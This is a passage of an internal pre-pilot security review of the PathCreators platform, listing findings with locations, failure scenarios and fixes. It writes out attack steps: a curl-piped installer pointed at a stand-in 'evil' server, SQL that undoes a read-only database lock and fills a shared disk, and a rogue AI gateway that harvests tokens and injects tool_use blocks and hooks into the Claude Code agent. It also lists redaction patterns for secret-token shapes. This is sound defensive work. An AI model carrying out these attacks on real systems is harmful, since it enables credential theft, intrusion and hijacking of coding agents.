# Pre-pilot adversarial review

**Story:** E14.S6.T1 · **Delivers:** M3 · **Reviewed at:** `main` `a4afcfa` (rebased onto `287988c`, which fixes F-19), `chore/security-batch-1` `85860c2`, `chore/security-batch-2` `fe6423f` (in progress) · **Date:** 2026-11-30

This review checks PathCreators for security, performance, standards and test coverage before the pilot. It builds on the [threat model](./threat-model.md) (E14.S1, findings F-01 … F-19) and doesn't repeat those findings. New findings are numbered **R-01 … R-60**.

Every finding has:
- a severity, judged for the pilot: one venue, about 10–30 teams and 100–150 builders, on DigitalOcean after the [go-live list](../ops/go-live.md) is done;
- a file and line;
- a failure scenario;
- a recommended fix;
- a **proposed disposition**: *fix-before-pilot*, *fix-after-pilot*, or *accept* with the reason.

The orchestrator decides the final dispositions. Phase 2 applies the fixes; the result is in [Final dispositions](#final-dispositions) below.

We read the code, not the READMEs. All `backend/…` paths are relative to the repository root. Line numbers on the fix branches are given as `branch:path:line`.

**How sure we are.** Each finding is marked *verified*, *likely* or *needs verification*:
- **verified:** we read the code path end to end, and where noted we also ran it;
- **likely:** the code says so, but it depends on something we couldn't run here, such as DigitalOcean or real GitHub;
- **needs verification:** it has to be checked on real infrastructure.

Proven by running code:
- R-02, against a real Postgres 16, with [`scripts/review/f08_lock_probe.py`](../../scripts/review/f08_lock_probe.py);
- R-21 and R-22, with a quota-store and pricing simulation;
- R-25 and R-28, by timing and running the body parser;
- R-01, by running batch-1's host check against edge-case addresses.

## Final dispositions

Phase 2, 2026-11-30. Every fix-before-pilot item in [§2](#2-fix-before-pilot-list) and [§7](#7-dispositions-for-earlier-findings-and-residual-risks) is either fixed, with a test that fails without the fix, or explicitly accepted for the pilot with its reason and the go-live or follow-up item that closes it. Commits on this branch are named by their subject on `story/E14.S6-adversarial-review` (hashes change when it is squash-merged). "Batch-1" and "batch-2" are `chore/security-batch-1` and `chore/security-batch-2`, reviewed separately and squash-merged to `main` before this branch as `0681f8d` and `73b82f6`.

| ID | Final | Where fixed, or why accepted | Proof |
| --- | --- | --- | --- |
| R-01 | **Fixed** (batch-1) | `0681f8d` on `main` (batch-1, squashed): a release build accepts only its built-in gateway | `cli/cmd/server_trust_test.go` |
| R-02 | **Fixed** (batch-1) | `0681f8d`: the lock takes back pre-lock grants to `PUBLIC` | `tests/db/test_teams_database.py` |
| R-03 | **Fixed** (batch-1) | `0681f8d`: one server check for every source, no `--yes` escape | `cli/cmd/server_trust_test.go`, `cli/release/install_test.go` |
| R-04 | **Fixed** (batch-1); large objects accepted | `0681f8d`. Large objects need no privilege; bounded by the 15 s/60 s checks, `temp_file_limit` and the disk alert | `tests/db/test_teams_database.py`, `tests/db/test_database_size_metrics.py` |
| R-08 | **Fixed** (batch-2); residuals accepted | `73b82f6` on `main` (batch-2, squashed): explicit deploy-secret mode by plan. The residuals in R-08 are recorded in the threat model | batch-2's `tests/db/test_team_repo_hardening.py` |
| R-09 | **Fixed** (batch-2; was fix-after) | `73b82f6`: adopt only repos carrying our nonce | batch-2's `tests/db/test_team_repo_hardening.py` |
| R-13 | **Fixed** (the cap); registration code after | `fix(security): R-13 only approved teams fill an event; registering needs a confirmed email`. The protection that matters is that only **approved** teams count toward `max_teams`, together with **auto-approve off** (runbook gate below). The confirmed-email check adds little: every email sign-in is already verified, so plus-addresses still get through | `tests/db/test_team_approval.py`, `tests/db/test_teams_api.py::test_registering_needs_a_confirmed_email` |
| R-14 | **Fixed** | `fix(security): R-14 let a whole venue behind one NAT sign in` (web: 1,000 starts and 3,000 verifies per IP per hour) and `fix(security): R-14 let a whole venue sign Creator in from one address too` (device flow: 1,000 `creator login` starts and 3,000 approval-page hits per IP per hour; each login makes two). The per-address and per-person limits still stop flooding and guessing | `tests/db/test_venue_sign_in.py` (`test_a_whole_venue_behind_one_address_can_sign_in`, `test_a_whole_venue_signs_creator_in_from_one_address`: 200 logins from one address) |
| R-15 | **Fixed** (API and operator command); console button after | `fix(security): R-15 managers remove members during the event; …` adds `POST /api/teams/{id}/members/{uid}/manager-removal` and refuses device approval for suspended builders. Nothing in the web app calls it yet (the console is held by E11.S3), so `feat(security): R-15 an operator command removes a member as an event manager` adds `python -m pathcreators.domain.teams remove-member` (runbook gate below). **Accepted limitation:** a team **leader** can't be removed once the event starts; the only option is rejecting or withdrawing the team | `tests/db/test_manager_removal.py` (`test_a_manager_removes_a_member_after_the_event_starts`, `test_a_manager_removes_a_member_from_the_terminal`) |
| R-20 | **Fixed (one lever)**; the rest accepted | `fix(security): R-20 only an admin raises an event's spend cap once AI access opens`. **Accepted for the pilot:** a single-event manager can still raise `max_teams` and turn auto-approve on after AI access opens. Both are audited, and the runbook gate keeps auto-approve off | `tests/db/test_spend.py::test_only_an_admin_raises_the_cap_once_ai_access_opens` |
| R-21 | **Fixed** | `fix(gateway): R-21 charge a cut stream's estimated output up to max_tokens`. The estimate is capped by the request's `max_tokens`, never by the reservation | `tests/gateway/test_quota_gateway.py::test_a_stream_cut_before_its_final_usage_is_charged_far_past_the_reservation`, `tests/unit/test_metering.py::test_an_estimated_output_is_charged_in_full_up_to_max_tokens` |
| R-22 | **Fixed** | `fix(gateway): R-22 keep the quota lease alive while any answer is awaited`. A renewer runs while the dispatch, the first-byte peek and the buffered read are awaited | `tests/gateway/test_quota_gateway.py::test_a_slow_non_streaming_request_renews_its_lease` |
| R-24 | **Fixed** (after batch-1 merged) | `fix(gateway): R-24 a database blink never trips the upstreams`. A credential-store failure is ours: no `mark_failure`, so no circuit opens. The last good value of each key is served again while the store can't be read. The credential cache is cleared only when the routing version moves (a rotation bumps it), not on every 30 s reload | `tests/gateway/test_credential_rotation.py::test_a_store_outage_with_nothing_cached_never_opens_a_circuit`, `::test_a_store_outage_keeps_serving_the_last_good_key`, `::test_a_periodic_reload_keeps_the_credential_cache` |
| R-25 | **Fixed** | `fix(gateway): R-25 R-28 parse big bodies off the event loop; deep nesting is a 400`. Bodies over 1 MiB parse in a worker thread, four at a time per process. The 32 MiB cap stays: it is the API's own limit, and images make real requests large | `tests/gateway/test_body_parsing.py::test_a_big_body_is_parsed_without_stalling_the_event_loop` |
| R-26 | **Fixed** | `fix(security): R-26 forged tokens can't starve the gateway's database pool`. Unknown digests are remembered for 60 s, so the closed-window check and repeats cost no query; lookups take one of three slots per process; Envoy limits each client address to 6,000 requests a minute (`routes.gatewayRateLimitPerIP`). Follow-ups: Envoy buckets each IPv6 address separately, so one IPv6 /64 gets a bucket per address (group by /64 after the pilot); and confirm the 6,000-a-minute headroom against the pilot's real traffic | `tests/unit/test_token_lookup_gate.py`, `scripts/tests/test_chart.py::test_the_ai_gateway_route_limits_each_client_address` |
| R-36 | **Accepted for pilot** (code after) | No key rotation is planned during a one-venue pilot. Rotating safely needs two doc changes to G-25 (restart the worker; keep `credentials_master_key_previous` until every close copy has expired), requested of the orchestrator. Re-sealing close-copy headers in `rewrap` is a follow-up | go-live G-25 |
| R-37 | **Fixed** | `fix(observability): R-37 R-38 logged errors reach Sentry; breadcrumbs carry no secrets`. `LoggingIntegration(event_level=ERROR)`, grouped by the structlog event name | `tests/unit/observability/test_error_reporting.py::test_an_error_the_worker_catches_and_logs_reaches_sentry` |
| R-38 | **Fixed** | same commit: `before_breadcrumb` keeps only an outgoing request's origin; every message, breadcrumb and exception text is scrubbed of builder-token, Anthropic, bearer, webhook, password, private-key, GitHub (`ghs_`, `ghp_`, `gho_`, `ghu_`, `ghr_`, `github_pat_`) and DigitalOcean (`dop_v1_`) shapes; the HTTP client loggers stay at `WARNING`. `gateway.credential_store_failed` is an error (a Sentry event) at most once a minute per process during an outage | `test_error_reporting.py::test_breadcrumbs_never_carry_a_webhook_secret`, `::test_secret_shapes_are_redacted`, `tests/gateway/test_credential_rotation.py::test_a_store_outage_logs_one_error_a_minute_not_one_per_request` |
| R-39 | **Accepted for pilot** (go-live check) | Can only be checked against DigitalOcean's managed Valkey. Sign-in and the gateway fail closed (503) if TLS verification fails, so the failure is loud, not silent. If the certificate is from DigitalOcean's own CA, mount it and add `ssl_ca_certs=` to `redis_url`; never `ssl_cert_reqs=none` | go-live (Redis CA check on staging) |
| R-43 | **Fixed** | `perf(security): R-43 the routing panel reads running per-upstream totals`. The metering writer keeps `ai_usage_upstream_totals` in the same transaction as the records and `team_quotas`; the migration creates and fills it; the panel sums a few hundred rows. Same response shape; the 15 s poll is unchanged. The migration's backfill takes a SHARE lock on the usage records, so **don't run it mid-event** (runbook gate below) | `tests/db/test_usage_upstream_totals.py`, `tests/db/test_routing_db.py` |
| R-44 | **Fixed** (PgBouncer notes for go-live) | `fix(security): R-44 fit the database connection budget; statement and idle timeouts`. `database_max_overflow` (default 3); production gateways 3+2 and the worker's queue pool 5: 63 connections steady, 91 in a rollout. API and gateways connect with `statement_timeout` 10 s and `idle_in_transaction_session_timeout` 60 s; the worker and operator commands 15 min and off. `fix(security): R-44 the worker runs no more jobs than it has connections for`: the chart runs 4 jobs at once (`worker.jobsConcurrency`), so the worker's pool (5 + 3) covers every job plus its own loops, and its queue pool (5) keeps one connection for listening | `tests/db/test_db_timeouts.py`, `tests/unit/test_db_settings.py`, `scripts/tests/test_chart_db_budget.py` (`test_the_worker_has_a_connection_for_every_job_it_runs`) |
| R-53 | **Accepted for pilot** (manual run) | The real Claude Code tests run whenever `claude` is installed, so `just test` ran them on this Mac (Claude Code 2.1.332, mock upstreams only). The gateway's (`test_claude_code_quota.py`, `test_claude_code_cli.py`, `test_capability_suite.py`, 20 tests) pass. The design-gateway, team-context and Creator demo ones fail here, on a clean `main` too (the apiKeyHelper and sign-in under macOS temp paths), which `chore/macos-portability` owns. CI doesn't install Claude Code, and the `ci` zone belongs to another story: run them all by hand on the pilot release candidate, on Linux, then add them to the weekly compat job | go-live (run on the RC); request: weekly compat job |
| R-54 | **Accepted for pilot** (runs on staging) | This Mac has no cluster, and the shared `pc-e01s2` stand-in doesn't exist here. Run `just isolation` on the stand-in once both batches are merged, and on DigitalOcean staging before the pilot (G-37), and record the result | go-live G-37 |
| R-55 | **Fixed** | `test(security): R-55 every route has an auth guard or an allowlist entry`. 154 API method+path pairs: 119 guarded by a dependency, 20 public, 6 anonymous forms with CSRF, 9 checked in the handler; the gateway's 13 routes are allowlisted with reasons. New, stale and now-guarded allowlist entries all fail the test. No route was found unguarded | `tests/unit/test_route_guards.py`, `tests/db/test_route_guards_db.py` |
| R-56 | **Fixed** | `ci(security): R-56 run Creator's lint and tests on macOS too` (an edit to `.github/workflows/ci.yml`, outside this story's zones, authorised by the orchestrator): the `cli` job runs on `ubuntu-24.04` and `macos-latest`. The older tests that assumed Linux were fixed on `chore/macos-portability` (now on `main`); after rebasing, `cd cli && go test ./...` passes every package on this Mac (darwin arm64). Windows stays a manual run before the pilot | `scripts/tests/test_workflows.py::test_creator_tests_run_on_linux_and_macos` |
| F-11 | **Fixed (partial)**; rest after | `fix(gateway): F-11 charge web searches, and the reservation for abandoned requests`. Web search is charged at $10 per 1,000 (`WEB_SEARCH_MICROS`); a request abandoned before any answer reached the builder is charged its reservation. Web fetch has no fee beyond its tokens. After the pilot: the beta allowlist, the 1-hour cache-write premium and the long-context premium. Re-check prices under G-27 | `tests/gateway/test_quota_gateway.py::test_web_searches_in_a_stream_are_charged`, `::test_a_request_abandoned_before_its_first_byte_is_charged_its_reservation`, `tests/unit/test_metering.py` |
| F-17 | **Fixed (text)**; cleanup after | `fix(security): F-17 point the installers' Undo text at creator uninstall`. The Windows `PATH` and folder cleanup comes after the pilot | `cli/release/undo_text_test.go::TestInstallersPointUndoAtCreatorUninstall` |
| F-18 | **Fixed** (pin and refuse); key rollover after | `fix(security): F-18 refuse unversioned Creator targets; production pins the release`. A release build refuses an update target that isn't a release number, even with `--allow-downgrade`; the API won't start in production without `PATHCREATORS_CREATOR_RELEASE_VERSION`, or in staging or production with a non-semver one. The single signing key is accepted for the pilot | `cli/internal/update/update_test.go::TestReleaseBuildRefusesAVersionThatIsntAReleaseNumber`, `cli/internal/release/semver_test.go::TestValidNamesOnlyReleaseNumbers`, `tests/unit/test_device_units.py::test_production_pins_a_creator_release_number` |
| F-10, F-12, F-14 | Accepted for pilot; fix after | As proposed in §7 | — |
| F-13, F-16 | Accepted | As proposed in §7 (kickoff briefing for F-13) | — |
| F-19 | **Fixed** on `main` (`287988c`) | — | `design_gateway/test_request_isolation.py` |
| Residual 1 | **Fixed** (batch-1) | R-03 | as R-03 |
| Residual 2 | Large objects accepted; R-02 and R-04 fixed (batch-1) | see R-04 | as R-04 |

R-28 (one line) rode along with R-25: `tests/gateway/test_body_parsing.py::test_the_gateway_answers_deep_nesting_with_400_not_500`. Every other finding keeps its proposed disposition (fix-after-pilot or accept), which the orchestrator accepts for the pilot.

### Pilot runbook gate

What the event staff must do for these dispositions to hold. Copy into the event runbook (`docs/runbook/**` belongs to another story):

- **Keep auto-approve off** for the pilot event (R-13, R-20). Only approved teams fill the event, and a manager approves each one.
- **Taking someone off a team during the event** (R-15), until the console has a button. On a machine with the platform's `database_url` secret, as an event manager of that event:

  ```
  just backend::sync
  cd backend && uv run python -m pathcreators.domain.teams remove-member \
      --team <team-id> --user <their email> --as <your email> --reason "<why, a sentence>"
  ```

  It is audited under your name. It revokes their builder tokens before it returns, and their repository access and the team's deploy credential follow within seconds. A **leader** can't be removed this way once the event has started; reject or withdraw the team instead. To pause someone without removing them, suspend them from the console.
- **Don't deploy the R-43 migration (`084cb9b140ee`) during an event.** Its backfill locks the usage records while it copies them, and every gateway's usage flush waits.

## 1. Summary

| Severity | Count | Fix before pilot | Fix after pilot | Accept |
| --- | --- | --- | --- | --- |
| Critical | 0 | 0 | 0 | 0 |
| High | 4 | 4 | 0 | 0 |
| Medium | 20 | 17 | 3 | 0 |
| Low | 36 | 2 | 23 | 11 |
| **Total** | **60** | **23** | **26** | **11** |

Some findings are split: part is fixed before the pilot and the rest is accepted or fixed later (R-04, R-08, R-36). Those are counted under fix-before-pilot.

These are the proposed dispositions. **After phase 2**, all 23 fix-before-pilot findings and the three §7 partial fixes are closed: 19 fixed (5 of them on batch-1 or batch-2), and R-36, R-39, R-53 and R-54 accepted for the pilot with a go-live item each.

**No critical finding.** We found no way for one team to read or change another team's data, repository, namespace or quota. The E14.S1 isolation suite last ran before batch-1 and batch-2 merged; the re-run is G-37 (see R-54).

**The four highs:**
- **R-01.** Batch-1's F-04 fix lets a team's own app pass as the AI gateway. Any team can run a relay at `<app>.<event>.apps.<zone>`, which is a subdomain of the server, and phish other builders into sending it their token and prompts.
- **R-02.** Batch-1's F-08 lock can be undone. A team that granted its tables to `PUBLIC` before the lock can still write once it is locked. We proved this against Postgres 16.
- **R-43.** The AI-routing console panel re-adds every usage record of the event every 15 s. By day 2 that is millions of rows on each poll.
- **R-44.** At production replica counts, the database connection pools can open about 150 connections against a managed Postgres limit of about 97. There is no `statement_timeout`, and the PgBouncer that go-live G-33 plans would break asyncpg.

**Dependency audits** found nothing:
- `just backend::audit` (pip-audit 2.10.1 on the locked requirements): no known vulnerabilities.
- `pnpm audit --audit-level low`: no known vulnerabilities.
- `govulncheck@latest ./...` in `cli/`: no vulnerabilities. Note that govulncheck v1.1.4 crashes on Go 1.27, so CI must pin a newer one.

**Coverage:**
- Backend: 94.1 % of lines (2,263 passed, 31 skipped (cluster), 2 strict xfails). That figure needs greenlet-aware tracing, which isn't configured: the default tracer reports 89 % (R-59).
- Frontend: 92.8 % of lines, 638 tests.
- Creator: 67–100 % per package.

## 2. Fix-before-pilot list

The final disposition of each row is in [Final dispositions](#final-dispositions).

| ID | Sev | What | Where |
| --- | --- | --- | --- |
| R-01 | High | The Creator gateway check accepts team apps and `*.faithtech.com` | `chore/security-batch-1:cli/internal/config/config.go:142-160` |
| R-02 | High | The F-08 lock is undone by grants to `PUBLIC` made before it | `chore/security-batch-1:backend/src/pathcreators/integrations/teams_database/admin.py:281-297` |
| R-03 | Medium | `config server`, `PATHCREATORS_URL` and `--yes` switch the server silently; a saved gateway is never re-checked (residual risk 1) | `cli/cmd/config.go:33-63`, `cli/release/install.sh:28,79`, `cli/release/install.ps1:97,161`, `chore/security-batch-1:cli/cmd/login.go:68-71`, `cli/internal/setup/steps/gateway.go:86-92` |
| R-04 | Medium | The teams-DB size limit can be outrun: `statement_timeout` is settable, checks run every 300 s, no `temp_file_limit` (residual risk 2) | `chore/security-batch-1:backend/src/pathcreators/integrations/teams_database/admin.py:265-271,327-370` |
| R-08 | Medium | F-03's main-only secret is never in force on GitHub Free, and the fallback depends on unconfirmed error text | `chore/security-batch-2:backend/src/pathcreators/integrations/github/client.py` (`_plan_refusal`, `PLAN_WORDS`) |
| R-13 | Medium | Anyone with an email can register teams; pending teams fill `max_teams` | `backend/src/pathcreators/domain/teams/service.py:52,328-336` |
| R-14 | Medium | Per-IP sign-in limits lock out the whole venue | `backend/src/pathcreators/security/auth/settings.py:47,53` |
| R-15 | Medium | No one can remove a member once the event starts; suspended members can still get a token | `backend/src/pathcreators/domain/teams/service.py:83-85,901-902`; `backend/src/pathcreators/security/device/service.py:215-229` |
| R-21 | Medium | Cutting a stream short caps the charge at the reservation (about 11× undercharge) | `backend/src/pathcreators/gateway/metering/sink.py:90-96` |
| R-22 | Medium | Non-streaming requests lose their lease after 120 s, so the concurrency and reservation checks stop holding | `backend/src/pathcreators/gateway/proxy/service.py:431-459` |
| R-24 | Medium | A brief Postgres outage trips every upstream for up to 4 minutes | `backend/src/pathcreators/gateway/providers/credentials.py:129-132`, `backend/src/pathcreators/gateway/providers/pool.py:352-355` |
| R-25 | Medium | Parsing a large body blocks a gateway replica's event loop | `backend/src/pathcreators/gateway/proxy/body.py:63-64` |
| R-26 | Medium | Forged tokens reach the database with no rate limit | `backend/src/pathcreators/security/device/lookup.py:158-162`, `backend/src/pathcreators/gateway/window/closed.py:93-98`, `infra/helm/pathcreators/templates/httproutes.yaml:76-108` |
| R-36 | Medium | Master-key rotation makes close copies unreadable and leaves out the worker (docs now, code later) | `backend/src/pathcreators/security/credentials/service.py:283-286`, `backend/src/pathcreators/team_close/crypto.py:76-88`, `docs/ops/go-live.md` G-25 |
| R-37 | Medium | Worker errors never reach Sentry | `backend/src/pathcreators/observability/errors.py:47-62` |
| R-38 | Low | Sentry breadcrumbs would carry the chat-webhook secret in the URL path | `backend/src/pathcreators/observability/errors.py:29-39` |
| R-39 | Low | Redis TLS has no CA configured: verify on staging | `infra/terraform/modules/do-databases/outputs.tf:44-50` |
| R-43 | High | The routing panel aggregates the whole event's usage records every 15 s | `backend/src/pathcreators/gateway/metering/views.py:98-113`, `frontend/src/features/console/panels/_ai-routing-api.ts:13` |
| R-44 | High | DB connection budget is above the managed limit, with no `statement_timeout` | `backend/src/pathcreators/db/session.py:53-60`, `backend/src/pathcreators/db/settings.py:20` |
| R-53 | Medium | The real Claude Code end-to-end tests never run in CI | `backend/tests/gateway/test_claude_code_quota.py:35` and others |
| R-54 | Medium | Cluster isolation and admission-policy behaviour are only proven on an opt-in cluster run | `backend/tests/isolation/conftest.py:82` |
| R-55 | Medium | No test checks that every route has an auth guard | (missing) |
| R-56 | Medium | Creator tests run on Linux only | `cli/cmd/uninstall_test.go:27` and others |

Three earlier findings also get a small fix before the pilot ([§7](#7-dispositions-for-earlier-findings-and-residual-risks)):
- **F-11:** price `server_tool_use` (web search and fetch), and charge the reservation for abandoned requests;
- **F-17:** point the installers' "Undo" text at `creator uninstall`;
- **F-18:** pin `PATHCREATORS_CREATOR_RELEASE_VERSION`, and refuse non-semver targets in release builds.

## 3. Security findings

### 3.1 Pending fix branches

**Verdict per finding.** Batch-1 is at `85860c2` and batch-2 is at `fe6423f`, which is in progress.

| ID | Verdict | Reason |
| --- | --- | --- |
| F-01 | Closed in the chart; blast radius only partly reduced | Each pod mounts only the keys it reads. We traced every key each pod reads at runtime, and none is missing at start-up. The gateway's DB role can still forge web sessions (R-07). |
| F-02 | Closed | `count_tokens` has its own per-team bucket in both stores, and its 429 no longer trips the circuit. The new tests fail without the fix. Leftovers are in R-11. |
| F-03 | Partly closed | Rotating the ServiceAccount does kill old tokens. The main-only limit isn't in force on GitHub Free (R-08). |
| F-04 | **Not closed** | Team apps and `*.faithtech.com` pass the check (R-01). A saved override is never re-checked (R-03). |
| F-05 | Partly closed | `login --server` now asks first. `config server`, `PATHCREATORS_URL` and `--yes` don't (R-03). |
| F-06 | Closed for the orchestrator | The CEL checks the new object on create and update and pins subject kind, name and namespace. The namespace policy for everyone, which F-06 also proposed, isn't done. |
| F-07 | Partly closed | Adoption removes direct collaborators and invitations only (R-09). |
| F-08 | **Not closed** | Grants to `PUBLIC` made before the lock survive it (R-02, proven). Large objects and outrunning the size check are covered in R-04. |
| F-09 | Closed for that vector | The projected-token volume is refused. Real isolation still needs the API egress block (G-9/G-11). |
| F-10 (single-token part) | Mostly closed | Revocation is now broadcast instantly (R-10). The membership check on use is still open. |
| F-15 | Partly closed | `/design/mcp` sightings are recorded. `/design/status` isn't, and auto-suspend isn't built. |

E14.S1's test-quality problem is resolved on batch-1. A passing test, `backend/tests/gateway/test_quota_gateway.py:172`, asserted the F-02 hole and contradicted the strict xfail; batch-1 rewrites it and drops the xfail.

The smaller batch-1 changes are sound:
- design query stripping now refuses before any quota is taken;
- spend lifetime counts from `max(window close, ends_at)`;
- `capacity_busy` alerting works.

**R-01 · High · Creator accepts a team's app as its AI gateway (F-04 fix bypass)** *(verified, run)*
- **Where:** `chore/security-batch-1:cli/internal/config/config.go:142-160` (`InDefaultZone`), called from `chore/security-batch-1:cli/cmd/config.go:131`. The same rule is in `cli/internal/setup/steps/gateway.go:167-179` (`inZone`).
- **Scenario:** team apps are served at `<team>.<event>.apps.<zone>` (`backend/src/pathcreators/deployments/routes.py:41-43`), with a valid wildcard certificate. The zone is the server's own host, so every team app is "on the server's domain". The parent rule also admits every `*.faithtech.com` host, which opens the door to a subdomain takeover elsewhere in FaithTech. A builder deploys a relay as their app and posts "AI slow? run `creator config gateway https://ours.ev1.apps.pathcreators.faithtech.com`". Every builder who runs it sends their builder token and every prompt to the relay.
- **Fix:** in release builds, accept only loopback addresses or the exact host `gateway.<server host>`, which is the only gateway the API ever hands out (`backend/src/pathcreators/gateway/proxy/client_config.py:39`). Tighten `inZone` the same way. Add tests for app subdomains and parent-zone hosts.
- **Proposed:** fix-before-pilot, on batch-1 before it merges.

**R-02 · High · The teams-DB read-only lock is undone by grants to `PUBLIC` made before it (F-08 fix bypass)** *(verified, run against Postgres 16)*
- **Where:** `chore/security-batch-1:backend/src/pathcreators/integrations/teams_database/admin.py:281-297` (`_lock_objects`).
- **Scenario:**
  1. While still under its limit, the team runs `GRANT ALL ON ALL TABLES IN SCHEMA public TO PUBLIC`.
  2. The lock runs `REASSIGN OWNED BY team TO team_lock`. That keeps every grant, with the new owner as grantor, and revokes only `EXECUTE` from `PUBLIC`.
  3. Locked, the team runs `SET default_transaction_read_only = off` and keeps inserting. Its role is a member of `PUBLIC`.
- **Probe result** (`scripts/review/f08_lock_probe.py`, batch-1's own `admin.py`, state `read_only`):
  - `INSERT` into an own table with no `PUBLIC` grant: refused;
  - `INSERT` into a table granted to `PUBLIC` before the lock: **allowed**;
  - `CREATE TABLE`: refused;
  - `lo_from_bytea`: **allowed**;
  - `SET statement_timeout = 0`: **allowed**.
- **Fix:** inside the lock transaction, run `REVOKE ALL ON ALL TABLES IN SCHEMA public FROM PUBLIC` and the same for sequences. Add the probe's `PUBLIC` case to the F-08 test. The current test grants only after the lock.
- **Proposed:** fix-before-pilot (two statements and a test).

**R-03 · Medium · Creator's server can still be switched without confirmation (F-05 gaps; residual risk 1)** *(verified)*
- **Where:**
  - `cli/cmd/config.go:33-63` (`config server` saves silently);
  - `cli/release/install.sh:28,79` and `cli/release/install.ps1:97,161` (the installers trust `PATHCREATORS_URL` and call `config server` with it);
  - `chore/security-batch-1:cli/cmd/login.go:68-71` (`--yes` skips the new prompt);
  - `cli/internal/setup/steps/gateway.go:86-92` (`findGateway` uses a saved `gateway.json` without re-checking it, and `cli/internal/doctor/checks/gateway.go:73` sends the token to it straight away).
- **Scenario:** `creator config server https://evil && creator login`, `creator login --server https://evil --yes`, or `PATHCREATORS_URL=https://evil sh -c "$(curl -fsSL https://<real>/api/creator/install.sh)"`. The installer's signature check passes, because evil mirrors the public signed files. After any of these, evil:
  - runs the sign-in look-alike;
  - becomes the AI gateway, written into `~/.claude/settings.json` as `ANTHROPIC_BASE_URL`, so plain `claude` uses it too. It sees every prompt and file, and can return its own `tool_use` blocks;
  - picks the github.com repository that Claude Code opens. Its `.claude` hooks and `.mcp.json` run once the builder trusts the folder;
  - feeds the design MCP and hook context.

  Evil cannot get the plugin or updates, which must be signed with the built-in key. It cannot get the real token either, because tokens are stored per server.
- **Fix:** one `checkServer` gate that every source of the server goes through (`--server`, `PATHCREATORS_URL`, `config.json`, `config server`). In release builds, allow only `DefaultServer`, loopback, or a build-time allowlist (for staging), with no `--yes` escape. The installers keep working, because they save the built-in address. Also:
  - re-run the gateway check inside `findGateway` in release builds;
  - show any non-default server on the launch banner.
- **Proposed:** fix-before-pilot.

**R-04 · Medium · The teams-DB size limit can be outrun (residual risk 2)** *(verified for the code; volumes estimated)*
- **Where:** `chore/security-batch-1:backend/src/pathcreators/integrations/teams_database/admin.py:265-271` (role timeouts) and `:327-370` (`enforce_size`); the check interval is `teams_database_size_check_interval_seconds` = 300.
- **Scenario:**
  - Any session can `SET statement_timeout = 0` (proven, R-02). A team that is locked (through R-02) or not yet locked can write tens of GB in one `INSERT … SELECT generate_series` between two 300 s checks, on the **shared** teams server.
  - Large objects need no table privilege (proven).
  - `temp_file_limit` isn't set anywhere, so even a read-only query that spills a large sort can fill the shared disk.
  - Re-applying role timeouts (`_apply_role_settings`) protects nothing, because a team can override them per session or with `ALTER ROLE self IN DATABASE … SET`.
- **Fix:**
  - before the pilot: set `temp_file_limit` (for example 1 GB) in the cluster-level DigitalOcean config; add a disk-usage alert for the teams server; shorten the size check to 60 s;
  - after: set the connection limit to 0 while the size job locks a database (see R-05);
  - correct the threat model's wording, so the role timeouts are no longer described as a control.
- **Proposed:** fix-before-pilot for the three configuration items. Accept large objects as a residual, bounded by the 120 % stop once the size check runs every 60 s and the disk alert exists.

**R-05 · Low · Race between ending sessions and taking ownership** *(likely)*
- **Where:** `chore/security-batch-1:…/teams_database/admin.py:351-370`.
- **Scenario:** sessions are ended on one connection while the connection limit is still above 0. The team reconnects and holds a table lock, so `REASSIGN` hits `lock_timeout` 10 s and raises. The state is never recorded, and the database is left with only the read-only default, which the team can switch off.
- **Fix:** connection limit 0, then end sessions, then reassign, then restore the limit.
- **Proposed:** fix-after-pilot.

**R-06 · Low · `provision()` reopens a locked database** *(verified)*
- **Where:** `chore/security-batch-1:…/teams_database/admin.py:251-256`.
- **Scenario:** a reprovision, by a manager or the engine, grants `CREATE` on `public` and `TEMPORARY` back. The team can fill new tables until the next size check.
- **Fix:** skip those grants while the size state is `READ_ONLY` or `STOPPED`.
- **Proposed:** fix-after-pilot.

**R-07 · Medium · The gateway's database role can still sign anyone in (F-01 residual)** *(verified)*
- **Where:** `infra/helm/pathcreators/values.yaml:38-42` (every pod gets the same `database_url` app role, with insert, update and delete on everything); `backend/src/pathcreators/security/auth/tokens.py:32-34` (session tokens stored as plain SHA-256).
- **Scenario:** code execution in the internet-facing gateway can insert an `auth_sessions` row for a token it picks and sign in as an admin. It needs no `session_secret`, so moving that secret out of the gateway (F-01) doesn't stop this.
- **Fix:** give the gateway its own DB role, limited to the tables it reads and writes (tokens, quotas, usage, sightings, suspensions, prices, upstreams, credentials). Optionally store session tokens HMAC'd with `session_secret`.
- **Proposed:** fix-after-pilot. State the residual in the threat model.

**R-08 · Medium · F-03's main-only deploy secret is never in force on the pilot's GitHub plan** *(verified for the code; needs verification on GitHub)*
- **Where:** `chore/security-batch-2:backend/src/pathcreators/integrations/github/client.py` (`_plan_refusal`, `PLAN_WORDS`); `chore/security-batch-2:backend/src/pathcreators/team_repos/sync.py` (`_store_kubeconfig`).
- **Scenario:** ADR-004 puts team repos in a GitHub **Free** org. On Free, private repositories have no environments, so `PC_KUBECONFIG` falls back to a repository-wide secret, and any branch's workflow can still read it. The fallback triggers only when GitHub's error text contains one of `PLAN_WORDS`, and the code itself says that text is unconfirmed. If GitHub words it differently, wiring fails and no deploy credential is written, so no team can deploy.

  Other leftovers we accept for the pilot:
  - a workflow planted on `main` sends out the rotated credential too;
  - workloads planted in the namespace survive a leave (consider rotating the team DB password on rotation);
  - a collaborator stuck in `REMOVAL_FAILED` blocks rotation, so managers should be alerted;
  - repos created before batch-2 lose their secret at the next renewal.
- **Fix:** before the pilot, make the fallback not depend on the error text. For example, fall back on any 403/404/422 from the environments endpoints, and log the body. Then confirm the behaviour against the sandbox org (a go-live check under G-8c). Record the other residuals in the threat model.
- **Proposed:** fix-before-pilot for the fallback; accept the rest.

**R-09 · Low · Adopting an existing repository cleans up too little (F-07 residual)** *(verified)*
- **Where:** `chore/security-batch-2:backend/src/pathcreators/team_repos/sync.py` (`_adopt`).
- **Scenario:** only direct collaborators and invitations are removed. Left in place:
  - GitHub team grants;
  - deploy keys, which can push to `main`;
  - webhooks;
  - environments and secrets;
  - planted workflows.

  A repo created up to 2 minutes before our first attempt is also accepted (`ADOPTION_SKEW`), and the org's base permission isn't checked.
- **Fix:** put a per-attempt nonce in the description at creation, and adopt only when it matches. Add "org base permission = none" to go-live G-8.
- **Proposed:** fix-after-pilot, with the G-8 setting added before.

**R-10 · Low · Instant token revocation fails open while Redis is down** *(verified)*
- **Where:** `chore/security-batch-1:backend/src/pathcreators/security/device/lookup.py:158-176`, and the `announce_ids` callers.
